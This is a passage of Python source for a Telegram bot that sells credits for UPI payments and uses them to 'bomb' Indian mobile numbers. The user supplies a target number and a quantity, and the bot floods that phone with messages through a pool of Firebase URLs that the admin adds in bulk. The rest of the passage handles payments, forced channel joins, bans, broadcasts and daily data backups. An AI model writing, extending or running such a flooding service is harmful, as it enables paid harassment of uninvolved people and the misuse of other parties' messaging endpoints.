        await q.edit_message_text("✅ Removed.", reply_markup=admin_kb())
        return

    if data == "adm_ban":
        pending[uid] = {"step": "adm_ban"}
        await q.edit_message_text("🚫 <b>Ban User</b>\n\nUser ID:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_unban":
        pending[uid] = {"step": "adm_unban"}
        await q.edit_message_text("✅ <b>Unban User</b>\n\nUser ID:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_upi":
        pending[uid] = {"step": "adm_upi"}
        await q.edit_message_text(f"⚙️ <b>Set UPI</b>\n\nCurrent: {get_setting('upi_id') or 'Not set'}\n\nNew UPI:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_broadcast":
        pending[uid] = {"step": "adm_broadcast"}
        await q.edit_message_text("📢 <b>Broadcast</b>\n\nMessage:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_export":
        conn = db(); c = conn.cursor()
        c.execute("SELECT * FROM users"); urows = c.fetchall()
        c.execute("SELECT * FROM payments"); prows = c.fetchall()
        c.execute("SELECT * FROM firebase_urls"); frows = c.fetchall()
        conn.close()
        buf = io.StringIO()
        w = csv.writer(buf)
        w.writerow(["type","user_id","username","credits","amount_inr","utr","status"])
        for u in urows:
            w.writerow(["user", u["user_id"], u.get("username",""), u["credits"], "", "", ""])
        for p in prows:
            w.writerow(["payment", p["user_id"], "", "", p["amount_inr"], p["utr_number"], p["status"]])
        for f in frows:
            w.writerow(["firebase", "", "", "", "", f["url"], f["status"]])
        buf.seek(0)
        fb = io.BytesIO(buf.getvalue().encode())
        fb.name = f"export_{datetime.now().strftime('%Y%m%d_%H%M')}.csv"
        await q.message.reply_document(fb, caption="💾 Export")
        await q.edit_message_text("✅ Exported.", reply_markup=admin_kb())
        return

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    upsert_user(update.effective_user)
    if is_blocked(uid):
        return
    st = pending.get(uid)
    text = (update.message.text or "").strip()
    if not st:
        await update.message.reply_text("Use /start.", reply_markup=main_menu(uid))
        return

    # ---------- UTR ----------
    if st["step"] == "utr":
        utr = text
        pid = st["plan_id"]
        plan = get_plan(pid)
        pending.pop(uid, None)
        if not plan:
            await update.message.reply_text("❌ Plan missing.")
            return
        conn = db(); c = conn.cursor()
        c.execute("SELECT 1 FROM used_utrs WHERE utr=?", (utr,))
        if c.fetchone():
            conn.close()
            await update.message.reply_text(f"❌ <b>UTR already used</b>\n\n<code>{utr}</code>", parse_mode="HTML", reply_markup=main_menu(uid))
            return
        conn.close()
        msg = await update.message.reply_text("🔍 Verifying UTR...")
        res = verify_utr_api(utr, plan["price_inr"])
        if res.get("status") == "success":
            amount = res.get("amount", plan["price_inr"])
            conn = db(); c = conn.cursor()
            c.execute("INSERT OR IGNORE INTO used_utrs (utr, uid, amount, used_at) VALUES (?,?,?,?)",
                      (utr, str(uid), amount, _now()))
            c.execute("""INSERT INTO payments (user_id, username, first_name, amount_inr, credits_awarded, utr_number, status, created_at, confirmed_at)
                         VALUES (?,?,?,?,?,?,'CONFIRMED',?,?)""",
                      (uid, update.effective_user.username, update.effective_user.first_name,
                       plan["price_inr"], plan["credits"], utr, _now(), _now()))
            c.execute("UPDATE users SET credits = credits + ?, total_spent_inr = total_spent_inr + ? WHERE user_id=?",
                      (plan["credits"], plan["price_inr"], uid))
            conn.commit(); conn.close()
            await msg.edit_text(
                f"✅ <b>Payment verified!</b>\n\n💰 ₹{amount} received\n🎁 +{plan['credits']} credits\n🔖 UTR: <code>{utr}</code>",
                parse_mode="HTML", reply_markup=main_menu(uid))
        else:
            err = res.get("message", "Payment not found")
            await msg.edit_text(f"❌ <b>Verification failed</b>\n\n{err}\n\nUTR: <code>{utr}</code>", parse_mode="HTML", reply_markup=main_menu(uid))
        return

    # ---------- BOMBING ----------
    if st["step"] == "bomb_target":
        if not (len(text) == 10 and text.isdigit() and text[0] in "6789"):
            await update.message.reply_text("❌ 10 digits, starting 6-9.")
            return
        st["target"] = text; st["step"] = "bomb_qty"
        await update.message.reply_text("📊 Quantity:", reply_markup=cancel_menu())
        return

    if st["step"] == "bomb_qty":
        try: qty = int(text)
        except ValueError: await update.message.reply_text("❌ Number bhejo."); return
        if qty < 1: await update.message.reply_text("❌ 1+"); return
        u = get_user(uid)
        if qty > u.get("credits", 0):
            await update.message.reply_text(f"❌ Not enough credits ({u.get('credits',0)}).")
            return
        target = st["target"]; pending.pop(uid, None)
        msg = await update.message.reply_text("💣 Bombing started...")
        sid = create_session(uid, target, "custom bomb", qty)
        async def progress(delivered, total):
            try:
                await msg.edit_text(f"💣 Bombing... {delivered}/{total}", parse_mode="HTML")
            except Exception: pass
        delivered = await firebase_dispatcher.deliver(target, "Hi", qty, on_progress=progress)
        finalize_session(sid, delivered)
        await msg.edit_text(f"✅ <b>Bombing complete</b>\n\n🎯 {target}\n📊 Sent: <b>{delivered}/{qty}</b>",
                            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    # ---------- FIREBASE ADD ----------
    if st["step"] == "fb_url":
        pending.pop(uid, None)
        add_firebase_url(text, uid)
        await update.message.reply_text("✅ Firebase URL added.", reply_markup=admin_kb())
        return

    if st["step"] == "fb_bulk":
        pending.pop(uid, None)
        lines = [l.strip() for l in text.splitlines() if l.strip()]
        added = 0
        for line in lines:
            if line.startswith("http") or "." in line:
                add_firebase_url(line, uid)
                added += 1
        await update.message.reply_text(f"✅ Added {added} Firebase URLs.", reply_markup=admin_kb())
        return

    # ---------- FORCE JOIN ADD ----------
    if st["step"] == "fj_channel_id":
        st["fj_id"] = text; st["step"] = "fj_link"
        await update.message.reply_text("🔗 Channel link (t.me/...):", reply_markup=cancel_menu())
        return

    if st["step"] == "fj_link":
        st["fj_link"] = text if text.startswith("http") else "https://" + text
        st["step"] = "fj_title"
        await update.message.reply_text("📝 Channel title (optional — /skip):", reply_markup=cancel_menu())
        return

    if st["step"] == "fj_title":
        title = "" if text.lower() == "/skip" else text
        pending.pop(uid, None)
        add_force_channel(st["fj_id"], st["fj_link"], title, uid)
        await update.message.reply_text("✅ Force join channel added.", reply_markup=admin_kb())
        return

    # ---------- PLAN ADD ----------
    if st["step"] == "plan_name":
        st["name"] = text; st["step"] = "plan_qr"
        await update.message.reply_text("📸 QR URL:", reply_markup=cancel_menu())
        return
    if st["step"] == "plan_qr":
        st["qr"] = text; st["step"] = "plan_price"
        await update.message.reply_text("💰 Price (₹):", reply_markup=cancel_menu())
        return
    if st["step"] == "plan_price":
        try: st["price"] = int(text)
        except ValueError: await update.message.reply_text("❌ Number."); return
        st["step"] = "plan_credits"
        await update.message.reply_text("🎁 Credits:", reply_markup=cancel_menu())
        return
    if st["step"] == "plan_credits":
        try: credits = int(text)
        except ValueError: await update.message.reply_text("❌ Number."); return
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("INSERT INTO plans (name, qr_url, price_inr, credits, active, created_at) VALUES (?,?,?,?,1,?)",
                  (st["name"], st["qr"], st["price"], credits, _now()))
        conn.commit(); conn.close()
        await update.message.reply_text(f"✅ Plan added: <b>{st['name']}</b>", parse_mode="HTML", reply_markup=admin_kb())
        return

    # ---------- ADMIN TEXT ----------
    if st["step"] == "adm_give":
        p = [x.strip() for x in text.split("|")]
        if len(p) != 2: await update.message.reply_text("❌ user_id | amount"); return
        pending.pop(uid, None)
        new = add_credits(int(p[0]), int(p[1]))
        await update.message.reply_text(f"✅ +{p[1]} → {p[0]} (now {new})", reply_markup=admin_kb())
        return
    if st["step"] == "adm_deduct":
        p = [x.strip() for x in text.split("|")]
        if len(p) != 2: await update.message.reply_text("❌ user_id | amount"); return
        pending.pop(uid, None)
        new = add_credits(int(p[0]), -int(p[1]))
        await update.message.reply_text(f"✅ -{p[1]} → {p[0]} (now {new})", reply_markup=admin_kb())
        return
    if st["step"] == "adm_ban":
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("UPDATE users SET is_blocked=1 WHERE user_id=?", (int(text),))
        conn.commit(); conn.close()
        await update.message.reply_text(f"🚫 Banned {text}.", reply_markup=admin_kb())
        return
    if st["step"] == "adm_unban":
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("UPDATE users SET is_blocked=0 WHERE user_id=?", (int(text),))
        conn.commit(); conn.close()
        await update.message.reply_text(f"✅ Unbanned {text}.", reply_markup=admin_kb())
        return
    if st["step"] == "adm_upi":
        pending.pop(uid, None)
        set_setting("upi_id", text)
        await update.message.reply_text("✅ UPI saved.", reply_markup=admin_kb())
        return
    if st["step"] == "adm_broadcast":
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("SELECT user_id FROM users WHERE is_blocked=0")
        rows = c.fetchall(); conn.close()
        sent = 0
        for r in rows:
            try:
                await ctx.bot.send_message(int(r["user_id"]), text)
                sent += 1
                await asyncio.sleep(0.05)
            except Exception: pass
        await update.message.reply_text(f"📢 Sent {sent}/{len(rows)}.", reply_markup=admin_kb())
        return

    await update.message.reply_text("Use /start.", reply_markup=main_menu(uid))

async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    pending.pop(update.effective_user.id, None)
    await update.message.reply_text("❌ Cancelled.", reply_markup=main_menu(update.effective_user.id))

# ============================================================
# DAILY BACKUP
# ============================================================
async def daily_backup_worker(app):
    while True:
        try:
            now = datetime.utcnow()
            target = now.replace(hour=21, minute=0, second=0, microsecond=0)
            if now >= target:
                target += timedelta(days=1)
            await asyncio.sleep((target - now).total_seconds())
            conn = db(); c = conn.cursor()
            c.execute("SELECT * FROM users"); urows = [dict(r) for r in c.fetchall()]
            c.execute("SELECT * FROM payments"); prows = [dict(r) for r in c.fetchall()]
            c.execute("SELECT * FROM sessions"); srows = [dict(r) for r in c.fetchall()]
            c.execute("SELECT * FROM firebase_urls"); frows = [dict(r) for r in c.fetchall()]
            c.execute("SELECT * FROM force_channels"); chrows = [dict(r) for r in c.fetchall()]
            conn.close()
            data = json.dumps({
                "users": urows, "payments": prows, "sessions": srows,
                "firebase": frows, "force_channels": chrows
            }, indent=2, default=str)
            bio = io.BytesIO(data.encode())
            bio.name = f"backup_{datetime.now().strftime('%Y%m%d')}.json"
            await app.bot.send_document(OWNER_ID, bio, caption="🗄️ Daily Backup")
            log.info("[backup] sent")
        except Exception as e:
            log.warning(f"[backup] failed: {e}")
            await asyncio.sleep(3600)

async def keep_alive():
    while True:
        try:
            conn = db(); c = conn.cursor(); c.execute("SELECT 1"); c.fetchone(); conn.close()
        except Exception:
            pass
        await asyncio.sleep(6 * 60 * 60)

# ============================================================
# MAIN
# ============================================================
def _ensure_event_loop():
    try:
        loop = asyncio.get_event_loop()
        if loop.is_closed():
            raise RuntimeError
    except RuntimeError:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

async def post_init(app):
    global BOT_APP
    BOT_APP = app
    _bg_tasks.append(asyncio.create_task(daily_backup_worker(app)))
    _bg_tasks.append(asyncio.create_task(keep_alive()))
    _bg_tasks.append(asyncio.create_task(firebase_scan_worker(app)))
    log.info("✅ Bot ready — background workers started")

def main():
    _ensure_event_loop()
    _start_health_server()
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(post_init)
        .connect_timeout(15.0)
        .read_timeout(15.0)
        .write_timeout(15.0)
        .pool_timeout(15.0)
        .build()
    )
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CallbackQueryHandler(on_button))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    log.info(f"💀 {BOT_NAME} — starting (Py {os.sys.version.split()[0]})")
    app.run_polling(allowed_updates=Update.ALL_TYPES, close_loop=False, drop_pending_updates=True)

if __name__ == "__main__":
    main()
